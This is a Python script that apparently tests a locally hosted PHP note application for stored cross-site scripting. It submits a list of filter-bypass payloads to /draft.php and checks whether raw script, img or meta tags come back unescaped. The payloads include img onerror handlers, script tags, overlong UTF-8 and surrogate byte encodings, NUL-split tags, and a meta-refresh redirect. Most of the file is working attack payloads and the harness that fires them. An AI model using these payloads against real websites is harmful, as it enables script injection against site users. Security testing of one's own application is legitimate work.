#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import re
import urllib.error
import urllib.parse
import urllib.request
from html.parser import HTMLParser
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '18080')}"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    r = urllib.request.Request(BASE + path, data=data, headers=headers or {})
    try:
        with OPENER.open(r, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as e:
        return e.code, dict(e.headers), e.read(1_000_000)


class TagCollector(HTMLParser):
    def __init__(self) -> None:
        super().__init__(convert_charrefs=False)
        self.tags: list[dict] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, str | None]]) -> None:
        self.tags.append({"tag": tag, "attrs": {k: v for k, v in attrs}, "pos": self.getpos()})


def create_note(name: bytes, memo: bytes, slot: str) -> str:
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=" + urllib.parse.quote_from_bytes(memo).encode(),
            b"slot=" + urllib.parse.quote(slot).encode(),
        ]
    )
    status, headers, body_bytes = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed status={status} loc={loc!r} body={body_bytes[:200]!r}")
    return loc


def analyze_case(label: str, name: bytes, memo: bytes) -> dict:
    loc = create_note(name, memo, "codex08-utf8-" + re.sub(r"[^a-z0-9]+", "-", label.lower())[:40])
    status, headers, body = req(loc)
    text = body.decode("utf-8", "replace")
    section_start = text.find('<section class="memo">')
    section_end = text.find("</section>", section_start + 1) if section_start != -1 else -1
    note_region = text[section_start:section_end] if section_start != -1 and section_end != -1 else text
    parser = TagCollector()
    parser.feed(note_region)
    interesting = [
        t
        for t in parser.tags
        if t["tag"] in {"script", "img", "svg", "meta", "iframe", "object", "form", "input", "a", "link", "style"}
        or any(k.startswith("on") for k in t["attrs"])
    ]
    return {
        "label": label,
        "location": loc,
        "status": status,
        "csp": headers.get("Content-Security-Policy", ""),
        "contains_raw_lt_script": "<script" in note_region.lower(),
        "contains_raw_lt_img": "<img" in note_region.lower(),
        "contains_raw_lt_meta": "<meta" in note_region.lower(),
        "contains_escaped_lt": "&lt;" in note_region,
        "contains_replacement": "\ufffd" in note_region,
        "interesting_tags": interesting[:30],
        "note_region": note_region[:1200],
    }


def main() -> int:
    cases = [
        ("normal-img-memo", b"name", b"</section><img src=x onerror=alert(1)>"),
        ("entity-img-memo", b"name", b"&#60;img src=x onerror=alert(1)&#62;"),
        ("overlong-img-memo", b"name", b"\xf0\x80\x80\xbcimg src=x onerror=alert(1)\xf0\x80\x80\xbe"),
        ("surrogate-script-memo", b"name", b"\xed\xa0\x80<script>alert(1)</script>\xed\xb0\x80"),
        ("nul-split-script-memo", b"name", b"<scr\x00ipt>alert(1)</scr\x00ipt>"),
        ("normal-meta-memo", b"name", b"</section><meta http-equiv=refresh content='0;url=/drop.php?slot=utf8-meta'>"),
        ("overlong-meta-memo", b"name", b"\xf0\x80\x80\xbcmeta http-equiv=refresh content='0;url=/drop.php?slot=utf8-meta'\xf0\x80\x80\xbe"),
        ("invalid-name-img", b"\xf0\x80\x80\xbcimg src=x onerror=alert(1)\xf0\x80\x80\xbe", b"memo"),
    ]
    results = [analyze_case(*case) for case in cases]
    report = {
        "base": BASE,
        "results": results,
        "raw_active_tag_cases": [
            r["label"] for r in results if r["contains_raw_lt_script"] or r["contains_raw_lt_img"] or r["contains_raw_lt_meta"]
        ],
        "interesting_tag_counts": {r["label"]: len(r["interesting_tags"]) for r in results},
    }
    (ROOT / "08_web_utf8_tokenizer_probe.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# web UTF-8 tokenizer probe", f"base={BASE}"]
    for r in results:
        lines.append(
            f"{r['label']}: status={r['status']} raw_script={r['contains_raw_lt_script']} "
            f"raw_img={r['contains_raw_lt_img']} raw_meta={r['contains_raw_lt_meta']} "
            f"escaped_lt={r['contains_escaped_lt']} replacement={r['contains_replacement']} "
            f"interesting_tags={len(r['interesting_tags'])}"
        )
    lines.append("raw_active_tag_cases=" + json.dumps(report["raw_active_tag_cases"]))
    (ROOT / "08_web_utf8_tokenizer_probe.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
